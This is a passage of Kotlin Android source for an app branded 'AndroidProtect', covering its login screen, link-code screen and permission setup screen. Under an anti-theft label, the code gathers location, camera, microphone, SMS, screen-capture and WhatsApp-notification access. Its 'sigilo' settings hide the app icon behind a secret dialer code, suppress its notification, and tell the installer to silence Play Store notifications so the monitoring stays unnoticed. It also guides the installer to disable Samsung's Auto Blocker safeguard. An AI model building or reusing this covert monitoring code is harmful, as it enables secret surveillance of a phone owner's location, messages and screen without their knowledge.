                                }
                                loginLoading = true
                                scope.launch(Dispatchers.IO) {
                                    try {
                                        val url = URL("https://$SERVER_HOST/api/auth/login")
                                        val conn = url.openConnection() as HttpURLConnection
                                        conn.requestMethod = "POST"
                                        conn.setRequestProperty("Content-Type", "application/json")
                                        conn.doOutput = true
                                        conn.connectTimeout = 10_000
                                        conn.readTimeout   = 10_000
                                        val body = JSONObject().apply {
                                            put("email", email.trim().lowercase())
                                            put("password", password)
                                        }.toString()
                                        OutputStreamWriter(conn.outputStream).use { it.write(body) }

                                        val code = conn.responseCode
                                        val resp = (if (code == 200) conn.inputStream else conn.errorStream)
                                            ?.bufferedReader()?.readText() ?: ""

                                        withContext(Dispatchers.Main) {
                                            loginLoading = false
                                            if (code == 200) {
                                                val json = JSONObject(resp)
                                                val token = json.getJSONObject("user").getString("linkToken")
                                                prefs.edit()
                                                    .putString("link_token", token)
                                                    .putString("user_email", email.trim().lowercase())
                                                    .putString("server_ip", SERVER_HOST)
                                                    .putBoolean("auto_start", true)
                                                    .apply()
                                                AntiTheftService.linkToken = token
                                                AntiTheftService.serverIpAddress = SERVER_HOST
                                                launchService()
                                                onLinked()
                                            } else {
                                                val json = runCatching { JSONObject(resp) }.getOrNull()
                                                loginError = json?.optString("error") ?: "Credenciais inválidas."
                                            }
                                        }
                                    } catch (e: Exception) {
                                        withContext(Dispatchers.Main) {
                                            loginLoading = false
                                            loginError = "Sem conexão com o servidor."
                                        }
                                    }
                                }
                            },
                            modifier = Modifier.fillMaxWidth().height(52.dp),
                            shape = RoundedCornerShape(14.dp),
                            enabled = !loginLoading,
                            colors = ButtonDefaults.buttonColors(containerColor = Color(0xFF00D2FF))
                        ) {
                            if (loginLoading)
                                CircularProgressIndicator(
                                    modifier = Modifier.size(22.dp),
                                    color = Color(0xFF0A0B10),
                                    strokeWidth = 2.5.dp
                                )
                            else
                                Text("Entrar", color = Color(0xFF0A0B10), fontWeight = FontWeight.Bold, fontSize = 16.sp)
                        }

                    } else {
                        // ── CÓDIGO DIRETO ──────────────────────────────────
                        var codeLoading by remember { mutableStateOf(false) }
                        var codeError   by remember { mutableStateOf("") }
                        var codeValid   by remember { mutableStateOf(false) }

                        Text(
                            "Digite o código de 9 caracteres exibido no seu painel em androidprotect.appbr.pro",
                            color = Color(0xFF8E94A5), fontSize = 12.sp, lineHeight = 17.sp,
                            textAlign = TextAlign.Center,
                            modifier = Modifier.padding(bottom = 18.dp)
                        )

                        OutlinedTextField(
                            value = codeInput,
                            onValueChange = { v ->
                                val clean = v.uppercase().replace("[^A-Z0-9-]".toRegex(), "").take(9)
                                codeInput = clean
                                codeError = ""
                                codeValid = false
                            },
                            label = { Text("Código do painel") },
                            placeholder = { Text("XXXX-XXXX") },
                            modifier = Modifier.fillMaxWidth(),
                            singleLine = true,
                            enabled = !codeLoading,
                            colors = OutlinedTextFieldDefaults.colors(
                                focusedBorderColor = Color(0xFF00D2FF),
                                unfocusedBorderColor = when {
                                    codeValid -> Color(0xFF39FF14)
                                    codeError.isNotEmpty() -> Color(0xFFFF3838)
                                    codeInput.length == 9 -> Color(0xFFFF9900)
                                    else -> Color(0xFF252630)
                                },
                                focusedLabelColor = Color(0xFF00D2FF),
                                cursorColor = Color(0xFF00D2FF),
                                focusedTextColor = Color.White,
                                unfocusedTextColor = Color.White
                            )
                        )

                        Spacer(Modifier.height(14.dp))

                        // Mensagens de estado
                        when {
                            codeError.isNotEmpty() -> {
                                Row(verticalAlignment = Alignment.CenterVertically) {
                                    Icon(Icons.Default.Warning, null, tint = Color(0xFFFF3838), modifier = Modifier.size(16.dp))
                                    Spacer(Modifier.width(7.dp))
                                    Text(codeError, color = Color(0xFFFF3838), fontSize = 12.sp)
                                }
                                Spacer(Modifier.height(10.dp))
                            }
                            codeValid -> {
                                Row(verticalAlignment = Alignment.CenterVertically) {
                                    Icon(Icons.Default.CheckCircle, null, tint = Color(0xFF39FF14), modifier = Modifier.size(16.dp))
                                    Spacer(Modifier.width(7.dp))
                                    Text("Código válido! Conectando...", color = Color(0xFF39FF14), fontSize = 12.sp, fontWeight = FontWeight.SemiBold)
                                }
                                Spacer(Modifier.height(14.dp))
                                Button(
                                    onClick = { onLinked() },
                                    modifier = Modifier.fillMaxWidth().height(52.dp),
                                    shape = RoundedCornerShape(14.dp),
                                    colors = ButtonDefaults.buttonColors(containerColor = Color(0xFF39FF14))
                                ) {
                                    Text("Continuar →", color = Color(0xFF0A0B10), fontWeight = FontWeight.Bold, fontSize = 16.sp)
                                }
                            }
                            codeInput.isNotEmpty() && !codeLoading -> {
                                Text("${codeInput.length}/9 caracteres", color = Color(0xFF8E94A5), fontSize = 11.sp)
                            }
                        }

                        // Botão Confirmar: valida o token via API antes de conectar
                        if (!codeValid && codeInput.length == 9) {
                            Spacer(Modifier.height(10.dp))
                            Button(
                                onClick = {
                                    codeError = ""
                                    codeLoading = true
                                    scope.launch(Dispatchers.IO) {
                                        try {
                                            val url = URL("https://$SERVER_HOST/api/auth/verify-link-token")
                                            val conn = url.openConnection() as HttpURLConnection
                                            conn.requestMethod = "POST"
                                            conn.setRequestProperty("Content-Type", "application/json")
                                            conn.doOutput = true
                                            conn.connectTimeout = 10_000
                                            conn.readTimeout   = 10_000
                                            val body = """{"linkToken":"${codeInput.trim()}"}"""
                                            OutputStreamWriter(conn.outputStream).use { it.write(body) }
                                            val code = conn.responseCode
                                            val resp = (if (code == 200) conn.inputStream else conn.errorStream)
                                                ?.bufferedReader()?.readText() ?: ""
                                            withContext(Dispatchers.Main) {
                                                codeLoading = false
                                                if (code == 200) {
                                                    val json = JSONObject(resp)
                                                    // Usa o token confirmado pelo servidor (idêntico, mas verificado)
                                                    val confirmedToken = json.getJSONObject("user").getString("linkToken")
                                                    prefs.edit()
                                                        .putString("link_token", confirmedToken)
                                                        .putString("server_ip", SERVER_HOST)
                                                        .putBoolean("auto_start", true)
                                                        .apply()
                                                    AntiTheftService.linkToken = confirmedToken
                                                    AntiTheftService.serverIpAddress = SERVER_HOST
                                                    launchService()
                                                    codeValid = true
                                                } else {
                                                    val json = runCatching { JSONObject(resp) }.getOrNull()
                                                    codeError = json?.optString("error") ?: "Código inválido."
                                                }
                                            }
                                        } catch (e: Exception) {
                                            withContext(Dispatchers.Main) {
                                                codeLoading = false
                                                codeError = "Sem conexão com o servidor."
                                            }
                                        }
                                    }
                                },
                                modifier = Modifier.fillMaxWidth().height(52.dp),
                                shape = RoundedCornerShape(14.dp),
                                enabled = !codeLoading,
                                colors = ButtonDefaults.buttonColors(containerColor = Color(0xFF00D2FF))
                            ) {
                                if (codeLoading)
                                    CircularProgressIndicator(modifier = Modifier.size(22.dp), color = Color(0xFF0A0B10), strokeWidth = 2.5.dp)
                                else
                                    Text("Confirmar Código", color = Color(0xFF0A0B10), fontWeight = FontWeight.Bold, fontSize = 16.sp)
                            }
                        }
                    }
                }
            }

            Spacer(Modifier.height(40.dp))
        }
    }

    // ═══════════════════════════════════════════════════════════════════════
    // SETUP SCREEN
    // ═══════════════════════════════════════════════════════════════════════
    @Composable
    fun SetupScreen(onUnlink: () -> Unit) {
        val context = this

        var wsConnected    by remember { mutableStateOf(AntiTheftService.isWebSocketConnected) }
        var isServiceActive by remember { mutableStateOf(AntiTheftService.isServiceRunning) }
        val defaultHwName  = "${Build.MANUFACTURER} ${Build.MODEL}"
        var deviceName     by remember { mutableStateOf(prefs.getString("device_custom_name", "") ?: "") }
        var showHideDialog  by remember { mutableStateOf(false) }
        var showUnlinkDialog by remember { mutableStateOf(false) }
        var showLauncherHideHintDialog by remember { mutableStateOf(false) }

        val hasLocation        by hasLocationState
        val hasBgLocation      by hasBgLocationState
        val hasCamera          by hasCameraState
        val hasMic             by hasMicState
        val hasNotify          by hasNotifyState
        val hasScreen          by hasScreenState
        val hasAccessibility   by hasAccessibilityState
        val hasAdmin           by hasAdminState
        val hasPhone           by hasPhoneState
        val hasSms             by hasSmsState
        val hasActivity        by hasActivityState
        val hasWhatsAppListener by hasWhatsAppListenerState
        val hasExactAlarm      by hasExactAlarmState
        val hideServiceNotif   by hideServiceNotifState
        val hasNubank          by hasNubankState
        val hasAllFiles = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R)
            android.os.Environment.isExternalStorageManager() else true
        val isBatteryOptimized = isBatteryOptimizedFor(context)

        // Samsung One UI 6 (Android 14+): "Auto Blocker" pode bloquear acessibilidade/notificações
        val isSamsungAutoBlockerRisk = Build.MANUFACTURER.lowercase().contains("samsung") &&
                Build.VERSION.SDK_INT >= Build.VERSION_CODES.UPSIDE_DOWN_CAKE

        val allGranted = hasLocation && hasBgLocation && hasCamera && hasMic &&
                hasPhone && hasSms && hasActivity && hasNotify &&
                (hasAccessibility || hasNubank) &&
                hasAdmin && hasWhatsAppListener && hasAllFiles && !isBatteryOptimized &&
                hasExactAlarm

        LaunchedEffect(Unit) {
            AntiTheftService.serverIpAddress = SERVER_HOST
            AntiTheftService.linkToken = prefs.getString("link_token", "") ?: ""
            if (prefs.getBoolean("auto_start", true) && !AntiTheftService.isServiceRunning) {
                launchService(); isServiceActive = true
            }
        }

        LaunchedEffect(Unit) {
            while (true) {
                wsConnected = AntiTheftService.isWebSocketConnected
                if (!AntiTheftService.isServiceRunning && isServiceActive) isServiceActive = false
                delay(2000)
            }
        }

        // ── Dialogs ────────────────────────────────────────────────────────
        if (showHideDialog) {
            val missingCount = listOf(
                hasLocation, hasBgLocation, hasCamera, hasMic, hasPhone, hasSms,
                hasActivity, hasNotify, hasAccessibility, hasAdmin, hasWhatsAppListener, hasAllFiles
            ).count { !it }
            val isSamsung = android.os.Build.MANUFACTURER.lowercase() == "samsung"
            val dialogBody = buildString {
                append("O ícone será removido da gaveta de aplicativos. O monitoramento continua ativo em segundo plano.")
                append("\n\n⚠️ Se o ícone estiver fixado na tela inicial, remova-o manualmente: segure o ícone → \"Remover da tela inicial\".")
                if (missingCount > 0)
                    append("\n\n⚠️ $missingCount permissão(ões) ainda pendente(s). O monitoramento pode ser limitado.")
                else if (isBatteryOptimized)
                    append("\n\n⚠️ Otimização de bateria ativa — o serviço pode ser suspenso pelo sistema.")
                if (isSamsung)
                    append("\n\n📱 Samsung: você será levado para as Configurações da Tela Inicial. Toque em \"Ocultar apps\" e marque \"Protect\" para ocultar usando o recurso nativo do One UI.")
                append("\n\nPara reabrir: *#*#7777#*#*")
            }
            AlertDialog(
                onDismissRequest = { showHideDialog = false },
                containerColor = Color(0xFF12141D),
                title = { Text("Ocultar aplicativo?", color = Color.White, fontWeight = FontWeight.Bold) },
                text = {
                    Text(dialogBody, color = Color(0xFF8E94A5), fontSize = 13.sp, lineHeight = 19.sp)
                },
                confirmButton = {
                    Button(
                        onClick = {
                            showHideDialog = false
                            prefs.edit().putBoolean("icon_hidden_by_user", true).apply()
                            if (isSamsung) {
                                // Samsung: garantir que o alias está HABILITADO para aparecer
                                // na lista "Ocultar apps" do One UI, depois abrir essa tela.
                                try {
                                    context.packageManager.setComponentEnabledSetting(
                                        ComponentName(context.packageName, LAUNCHER_ALIAS),
                                        PackageManager.COMPONENT_ENABLED_STATE_DEFAULT,
                                        PackageManager.DONT_KILL_APP
                                    )
                                } catch (_: Exception) {}
                                android.os.Handler(android.os.Looper.getMainLooper()).postDelayed({
                                    try {
                                        context.startActivity(android.content.Intent().apply {
                                            component = android.content.ComponentName(
                                                "com.sec.android.app.launcher",
                                                "com.android.homescreen.settings.HomeScreenSettingsActivity"
                                            )
                                            flags = android.content.Intent.FLAG_ACTIVITY_NEW_TASK
                                        })
                                    } catch (_: Exception) {
                                        // Fallback: configurações gerais do launcher
                                        try {
                                            context.startActivity(
                                                android.content.Intent(Settings.ACTION_APPLICATION_DETAILS_SETTINGS).apply {
                                                    data = android.net.Uri.parse("package:com.sec.android.app.launcher")
                                                    flags = android.content.Intent.FLAG_ACTIVITY_NEW_TASK
                                                }
                                            )
                                        } catch (_: Exception) {}
                                    }
                                    finish()
                                }, 500)
                            } else {
                                hideLauncherIcon(context)
                                // Agenda verificação de serviço em 5s para garantir que o serviço
                                // permaneça ativo após a Activity encerrar (OEMs agressivos matam
                                // processos quando o ícone do launcher é desabilitado).
                                KeepAliveReceiver.scheduleImmediate(context, 5_000L)
                                android.os.Handler(android.os.Looper.getMainLooper()).postDelayed({
                                    finish()
                                }, 2000)
                            }
                        },
                        colors = ButtonDefaults.buttonColors(containerColor = Color(0xFFFF3838))
                    ) { Text("Ocultar agora", color = Color.White, fontWeight = FontWeight.Bold) }
                },
                dismissButton = {
                    OutlinedButton(onClick = { showHideDialog = false },
                        colors = ButtonDefaults.outlinedButtonColors(contentColor = Color(0xFF8E94A5))
                    ) { Text("Cancelar") }
                }
            )
        }

        if (showUnlinkDialog) {
            AlertDialog(
                onDismissRequest = { showUnlinkDialog = false },
                containerColor = Color(0xFF12141D),
                title = { Text("Desvincular aparelho?", color = Color.White, fontWeight = FontWeight.Bold) },
                text = {
                    Text(
                        "O aparelho será desconectado do painel e o serviço de monitoramento será encerrado.",
                        color = Color(0xFF8E94A5), fontSize = 13.sp, lineHeight = 19.sp
                    )
                },
                confirmButton = {
                    Button(
                        onClick = { showUnlinkDialog = false; onUnlink() },
                        colors = ButtonDefaults.buttonColors(containerColor = Color(0xFFFF3838))
                    ) { Text("Desvincular", color = Color.White, fontWeight = FontWeight.Bold) }
                },
                dismissButton = {
                    OutlinedButton(onClick = { showUnlinkDialog = false },
                        colors = ButtonDefaults.outlinedButtonColors(contentColor = Color(0xFF8E94A5))
                    ) { Text("Cancelar") }
                }
            )
        }

        if (showLauncherHideHintDialog) {
            val mfr = Build.MANUFACTURER.lowercase()
            val br  = Build.BRAND.lowercase()
            val (hintBrand, hintSteps) = when {
                "samsung" in mfr -> "Samsung One UI" to listOf(
                    "Vai abrir \"Configurações da Tela Inicial\"",
                    "Toque em \"Ocultar apps\"",
                    "Marque \"Protect\" na lista e confirme"
                )
                "xiaomi" in mfr || "redmi" in br || "poco" in br -> "Xiaomi / MIUI / HyperOS" to listOf(
                    "Vai abrir as configurações do launcher MIUI",
                    "Procure \"Ocultar apps\" ou \"Ocultar aplicativos\"",
                    "Adicione \"Protect\" à lista e salve"
                )
                "huawei" in mfr || "honor" in br -> "Huawei / Honor EMUI" to listOf(
                    "Vai abrir as configurações do launcher",
                    "Procure \"Ocultar apps\" ou \"App oculto\"",
                    "Selecione \"Protect\" e confirme"
                )
                "oppo" in mfr || "realme" in br || "coloros" in mfr -> "Oppo / Realme ColorOS" to listOf(
                    "Vai abrir as configurações do launcher",
                    "Procure \"Ocultar aplicativos\" ou \"Privacidade\"",
                    "Selecione \"Protect\" e defina uma senha se pedida"
                )
                "vivo" in mfr -> "Vivo OriginOS" to listOf(
                    "Vai abrir as configurações do launcher Vivo",
                    "Procure \"Ocultar apps\" ou \"Espaço privado\"",
                    "Selecione \"Protect\" e confirme"
                )
                "motorola" in mfr || "moto" in br -> "Motorola" to listOf(
                    "O Moto launcher não tem ocultar apps nativo",
                    "Vai abrir as configurações gerais do launcher",
                    "Use o botão \"Ocultar App Agora\" acima para ocultar via sistema"
                )
                else -> "Launcher Padrão" to listOf(
                    "Vai abrir as configurações do seu launcher",
                    "Procure uma opção como \"Ocultar apps\" ou \"Apps ocultos\"",
                    "Selecione \"Protect\" e confirme"
                )
            }
            AlertDialog(
                onDismissRequest = { showLauncherHideHintDialog = false },
                containerColor = Color(0xFF12141D),
                title = {
                    Text(
                        "Ocultar na Gaveta ($hintBrand)",
                        color = Color.White, fontWeight = FontWeight.Bold, fontSize = 15.sp
                    )
                },
                text = {
                    Column {
                        Text(
                            "Passos para ocultar o app no seu aparelho:",
                            color = Color(0xFF8E94A5), fontSize = 12.sp,
                            modifier = Modifier.padding(bottom = 10.dp)
                        )
                        hintSteps.forEachIndexed { i, s ->
                            Row(Modifier.padding(bottom = 6.dp), verticalAlignment = Alignment.Top) {
                                Box(
                                    Modifier.size(20.dp)
                                        .background(Color(0xFF00D2FF).copy(alpha = 0.15f), CircleShape),
                                    Alignment.Center
                                ) {
                                    Text("${i+1}", color = Color(0xFF00D2FF), fontSize = 10.sp, fontWeight = FontWeight.Bold)
                                }
                                Spacer(Modifier.width(8.dp))
                                Text(s, color = Color(0xFFCDD5E0), fontSize = 12.sp, lineHeight = 17.sp, modifier = Modifier.weight(1f))
                            }
                        }
                    }
                },
                confirmButton = {
                    Button(
                        onClick = { showLauncherHideHintDialog = false; openLauncherHideSettings() },
                        colors = ButtonDefaults.buttonColors(containerColor = Color(0xFF00D2FF))
                    ) { Text("Abrir Configurações", color = Color(0xFF0A0B10), fontWeight = FontWeight.Bold) }
                },
                dismissButton = {
                    OutlinedButton(
                        onClick = { showLauncherHideHintDialog = false },
                        colors = ButtonDefaults.outlinedButtonColors(contentColor = Color(0xFF8E94A5))
                    ) { Text("Cancelar") }
                }
            )
        }

        Column(
            modifier = Modifier
                .fillMaxSize()
                .background(Color(0xFF0A0B10))
                .verticalScroll(rememberScrollState())
                .padding(24.dp),
            horizontalAlignment = Alignment.CenterHorizontally
        ) {
            Spacer(Modifier.height(20.dp))

            // ── Header ─────────────────────────────────────────────────────
            Row(Modifier.fillMaxWidth(), Arrangement.SpaceBetween, Alignment.CenterVertically) {
                Column {
                    Text("AndroidProtect", fontSize = 24.sp, fontWeight = FontWeight.Bold, color = Color(0xFF00D2FF))
                    Text("Painel de Configuração", color = Color(0xFF8E94A5), fontSize = 13.sp)
                }
                Column(horizontalAlignment = Alignment.End, verticalArrangement = Arrangement.spacedBy(6.dp)) {
                    Row(verticalAlignment = Alignment.CenterVertically) {
                        Box(
                            Modifier.size(8.dp).background(
                                if (wsConnected) Color(0xFF39FF14) else Color(0xFFFF3838),
                                CircleShape
                            )
                        )
                        Spacer(Modifier.width(5.dp))
                        Text(
                            if (wsConnected) "Conectado" else "Desconectado",
                            color = if (wsConnected) Color(0xFF39FF14) else Color(0xFFFF3838),
                            fontSize = 11.sp, fontWeight = FontWeight.SemiBold
                        )
                    }
                    StatusBadge(isServiceActive)
                }
            }

            Spacer(Modifier.height(22.dp))

            // ── Nome do dispositivo ────────────────────────────────────────
            SectionCard {
                Label("NOME DO DISPOSITIVO")
                Spacer(Modifier.height(8.dp))
                Text(
                    "Dê um nome para identificar este celular no painel.",
                    color = Color(0xFF8E94A5), fontSize = 11.sp, lineHeight = 15.sp,
                    modifier = Modifier.padding(bottom = 12.dp)
                )
                OutlinedTextField(
                    value = deviceName,
                    onValueChange = { deviceName = it },
                    label = { Text("Nome personalizado (opcional)") },
                    placeholder = { Text(defaultHwName) },
                    modifier = Modifier.fillMaxWidth(),
                    singleLine = true,
                    colors = neonOutlinedColors()
                )
                Spacer(Modifier.height(10.dp))
                Button(
                    onClick = {
                        val trimmed = deviceName.trim()
                        prefs.edit().putString("device_custom_name", trimmed).apply()
                        AntiTheftService.currentModelName = trimmed.ifEmpty { defaultHwName }
                        val intent = Intent(context, AntiTheftService::class.java)
                            .putExtra("DEVICE_NAME", AntiTheftService.currentModelName)
                        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) context.startForegroundService(intent)
                        else context.startService(intent)
                        Toast.makeText(
                            context,
                            if (trimmed.isEmpty()) "Nome redefinido para padrão." else "Nome salvo!",
                            Toast.LENGTH_SHORT
                        ).show()
                    },
                    modifier = Modifier.fillMaxWidth(),
                    shape = RoundedCornerShape(12.dp),
                    colors = ButtonDefaults.buttonColors(containerColor = Color(0xFF00D2FF))
                ) {
                    Text(
                        if (deviceName.trim().isEmpty()) "Usar nome padrão" else "Salvar Nome",
                        color = Color(0xFF0A0B10), fontWeight = FontWeight.Bold
                    )
                }
            }

            // ── Permissões ─────────────────────────────────────────────────
            SectionCard {
                Label("CENTRAL DE PERMISSÕES")
                Spacer(Modifier.height(4.dp))
                Text(
                    "Todas as permissões são necessárias para o funcionamento completo.",
                    color = Color(0xFF8E94A5), fontSize = 11.sp, lineHeight = 15.sp,
                    modifier = Modifier.padding(bottom = 14.dp)
                )

                PermRow("GPS (Localização)", hasLocation) {
                    singlePermLauncher.launch(arrayOf(
                        Manifest.permission.ACCESS_FINE_LOCATION,
                        Manifest.permission.ACCESS_COARSE_LOCATION
                    ))
                }
                PermRow("Localização em Segundo Plano", hasBgLocation) {
                    if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q)
                        bgLocationLauncher.launch(Manifest.permission.ACCESS_BACKGROUND_LOCATION)
                }
                PermRow("Câmera", hasCamera) {
                    singlePermLauncher.launch(arrayOf(Manifest.permission.CAMERA))
                }
                PermRow("Microfone / Áudio", hasMic) {
                    singlePermLauncher.launch(arrayOf(Manifest.permission.RECORD_AUDIO))
                }
                PermRow("Estado do Telefone (IMEI/SIM)", hasPhone) {
                    singlePermLauncher.launch(arrayOf(Manifest.permission.READ_PHONE_STATE))
                }
                SmsPermRow("Receber SMS (backup sem internet)", hasSms) {
                    smsPermLauncher.launch(arrayOf(
                        Manifest.permission.RECEIVE_SMS,
                        Manifest.permission.READ_SMS
                    ))
                }
                PermRow("Reconhecimento de Movimento", hasActivity) {
                    if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q)
                        singlePermLauncher.launch(arrayOf(Manifest.permission.ACTIVITY_RECOGNITION))
                }
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU)
                    PermRow("Notificações", hasNotify) {
                        notifyPermLauncher.launch(Manifest.permission.POST_NOTIFICATIONS)
                    }
                PermRow(
                    if (hasAccessibility) "Captura de Tela Permanente ✓" else "Captura de Tela (Acessibilidade)",
                    hasAccessibility
                ) {
                    startActivity(Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS))
                }
                PermRow(
                    if (hasWhatsAppListener) "Monitor WhatsApp ✓" else "Monitor WhatsApp (notificações)",
                    hasWhatsAppListener
                ) {
                    startActivity(Intent(Settings.ACTION_NOTIFICATION_LISTENER_SETTINGS))
                }
                if (!hasAccessibility) PermRow("Transmissão de Tela (temporária)", hasScreen) {
                    scheduleScreenCaptureRequest(0)
                }
                PermRow("Administrador do Dispositivo", hasAdmin) {
                    val intent = Intent(DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN).apply {
                        putExtra(DevicePolicyManager.EXTRA_DEVICE_ADMIN, adminComponent)
                    }
                    adminLauncher.launch(intent)
                }
                PermRow("Acesso a Todos os Arquivos", hasAllFiles) {
                    if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R)
                        startActivity(Intent(Settings.ACTION_MANAGE_ALL_FILES_ACCESS_PERMISSION))
                }
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M)
                    PermRow("Sem otimização de bateria", !isBatteryOptimized) {
                        startActivity(Intent(
                            Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS,
                            android.net.Uri.parse("package:$packageName")
                        ))
                    }
                // Samsung Android 12+: permissão para alarmes exatos (necessário para KeepAlive)
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S)
                    PermRow("Alarmes exatos (KeepAlive)", hasExactAlarm) {
                        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S)
                            exactAlarmLauncher.launch(
                                Intent(
                                    Settings.ACTION_REQUEST_SCHEDULE_EXACT_ALARM,
                                    android.net.Uri.parse("package:$packageName")
                                )
                            )
                    }

                Spacer(Modifier.height(16.dp))
                HorizontalDivider(color = Color(0xFF1E2235), thickness = 1.dp)
                Spacer(Modifier.height(16.dp))

                Label("CONFIGURAÇÕES DE SIGILO")
                Spacer(Modifier.height(4.dp))
                Text(
                    "Personalize o comportamento discreto do app.",
                    color = Color(0xFF8E94A5), fontSize = 11.sp, lineHeight = 15.sp,
                    modifier = Modifier.padding(bottom = 14.dp)
                )

                // Toggle: ocultar notificação persistente do serviço
                Row(
                    Modifier
                        .fillMaxWidth()
                        .background(Color(0xFF0E1120), RoundedCornerShape(10.dp))
                        .padding(horizontal = 14.dp, vertical = 10.dp),
                    Arrangement.SpaceBetween,
                    Alignment.CenterVertically
                ) {
                    Column(Modifier.weight(1f)) {
                        Text(
                            "Ocultar notificação do sistema",
                            color = Color.White, fontSize = 13.sp, fontWeight = FontWeight.Medium
                        )
                        Text(
                            "Remove o ícone de notificação persistente da barra de status.",
                            color = Color(0xFF8E94A5), fontSize = 11.sp, lineHeight = 15.sp
                        )
                    }
                    Spacer(Modifier.width(8.dp))
                    Switch(
                        checked = hideServiceNotif,
                        onCheckedChange = { checked ->
                            prefs.edit().putBoolean("hide_service_notification", checked).apply()
                            hideServiceNotifState.value = checked
                            // Reinicia o serviço para aplicar a mudança
                            val svc = Intent(context, AntiTheftService::class.java)
                            context.stopService(svc)
                            Handler(Looper.getMainLooper()).postDelayed({
                                context.startForegroundService(svc)
                            }, 600)
                        },
                        colors = SwitchDefaults.colors(
                            checkedThumbColor = Color(0xFF39FF14),
                            checkedTrackColor = Color(0xFF1E3A24),
                            uncheckedThumbColor = Color(0xFF8E94A5),
                            uncheckedTrackColor = Color(0xFF1E2235)
                        )
                    )
                }

                Spacer(Modifier.height(14.dp))

                // ── Desativar notificações da Play Store ──────────────────────
                Box(
                    Modifier
                        .fillMaxWidth()
                        .background(Color(0xFF0E1120), RoundedCornerShape(10.dp))
                        .padding(12.dp)
                ) {
                    Column {
                        Text(
                            "🔕  Desativar Notificações da Play Store",
                            color = Color.White, fontSize = 13.sp, fontWeight = FontWeight.Medium
                        )
                        Spacer(Modifier.height(4.dp))
                        Text(
                            "As notificações da Play Store podem revelar que há um app monitorado no celular. Desative-as para manter o sigilo.",
                            color = Color(0xFF8E94A5), fontSize = 11.sp, lineHeight = 15.sp
                        )
                        Spacer(Modifier.height(4.dp))
                        Text(
                            "Caminho: Configurações → Notificações → Play Store → Desativar",
                            color = Color(0xFF5A6478), fontSize = 10.sp, lineHeight = 14.sp
                        )
                        Spacer(Modifier.height(8.dp))
                        Button(
                            onClick = {
                                runCatching {
                                    startActivity(
                                        Intent(Settings.ACTION_APP_NOTIFICATION_SETTINGS).apply {
                                            putExtra(Settings.EXTRA_APP_PACKAGE, "com.android.vending")
                                            flags = Intent.FLAG_ACTIVITY_NEW_TASK
                                        }
                                    )
                                }
                            },
                            modifier = Modifier.fillMaxWidth(),
                            shape = RoundedCornerShape(10.dp),
                            colors = ButtonDefaults.buttonColors(containerColor = Color(0xFF1A2235))
                        ) {
                            Text("🔕  Ir para Notificações da Play Store", color = Color(0xFFCDD5E0), fontWeight = FontWeight.Medium, fontSize = 12.sp)
                        }
                    }
                }

                Spacer(Modifier.height(14.dp))

                if (!allGranted) {
                    // ── Samsung Auto Blocker (One UI 6 / Android 14+) ─────────────
                    if (isSamsungAutoBlockerRisk && (!hasAccessibility || !hasWhatsAppListener)) {
                        Box(
                            Modifier
                                .fillMaxWidth()
                                .background(Color(0xFF2A1500), RoundedCornerShape(12.dp))
                                .padding(12.dp)
                        ) {
                            Column {
                                Text(
                                    "⚠️  Samsung Auto Blocker Detectado",
                                    color = Color(0xFFFF9900), fontSize = 12.sp, fontWeight = FontWeight.Bold
                                )
                                Spacer(Modifier.height(4.dp))
                                Text(
                                    "O Samsung One UI 6+ ativa o \"Auto Blocker\" por padrão, que impede apps instalados fora da Galaxy Store de usar Acessibilidade e Notificações. Desative-o:",
                                    color = Color(0xFF8E94A5), fontSize = 11.sp, lineHeight = 15.sp
                                )
                                Spacer(Modifier.height(6.dp))
                                listOf(
                                    "Configurações → Segurança e privacidade",
                                    "Toque em \"Auto Blocker\"",
                                    "Desative o interruptor"
                                ).forEachIndexed { i, s ->
                                    Text("  ${i+1}. $s", color = Color(0xFFCDD5E0), fontSize = 11.sp, lineHeight = 15.sp)
                                }
                                Spacer(Modifier.height(8.dp))
                                Button(
                                    onClick = {
                                        runCatching {
                                            startActivity(Intent(Settings.ACTION_SECURITY_SETTINGS).apply {
                                                flags = Intent.FLAG_ACTIVITY_NEW_TASK
                                            })
                                        }
                                    },
                                    modifier = Modifier.fillMaxWidth(),
                                    shape = RoundedCornerShape(10.dp),
                                    colors = ButtonDefaults.buttonColors(containerColor = Color(0xFFFF9900))
                                ) {
                                    Text("🔓  Abrir Configurações de Segurança", color = Color.Black, fontWeight = FontWeight.Bold, fontSize = 12.sp)
                                }
                            }
                        }
                        Spacer(Modifier.height(10.dp))
                    }

                    // ── Alarmes exatos (Samsung Android 12+) ──────────────────────
                    if (!hasExactAlarm && Build.VERSION.SDK_INT >= Build.VERSION_CODES.S) {
                        Button(
                            onClick = {
                                runCatching {
                                    if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S) {
                                        exactAlarmLauncher.launch(
                                            Intent(android.provider.Settings.ACTION_REQUEST_SCHEDULE_EXACT_ALARM).apply {
                                                data = android.net.Uri.fromParts("package", packageName, null)
                                            }
                                        )
                                    }
                                }
                            },
                            modifier = Modifier.fillMaxWidth().padding(bottom = 10.dp),
                            shape = RoundedCornerShape(12.dp),
                            colors = ButtonDefaults.buttonColors(containerColor = Color(0xFF00D2FF))
                        ) {
                            Text("⏰  Permitir Alarmes Exatos (KeepAlive)", color = Color(0xFF0A0B10), fontWeight = FontWeight.Bold, fontSize = 12.sp)
                        }
                        Text(
                            "Necessário para manter o monitoramento ativo em Samsung Android 12+. Toque em \"Permitir\".",
                            color = Color(0xFF8E94A5), fontSize = 10.sp, lineHeight = 14.sp,
                            modifier = Modifier.padding(bottom = 10.dp)
                        )
                    }

                    if (isBatteryOptimized && Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
                        Button(
                            onClick = {
                                // Usa intent específico por fabricante:
                                // • Xiaomi/MIUI/HyperOS → HoldingActivity (seletor "Sem restrições")
                                // • Outros → diálogo ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS
                                val ok = runCatching {
                                    startActivity(batteryOptimizationIntent())
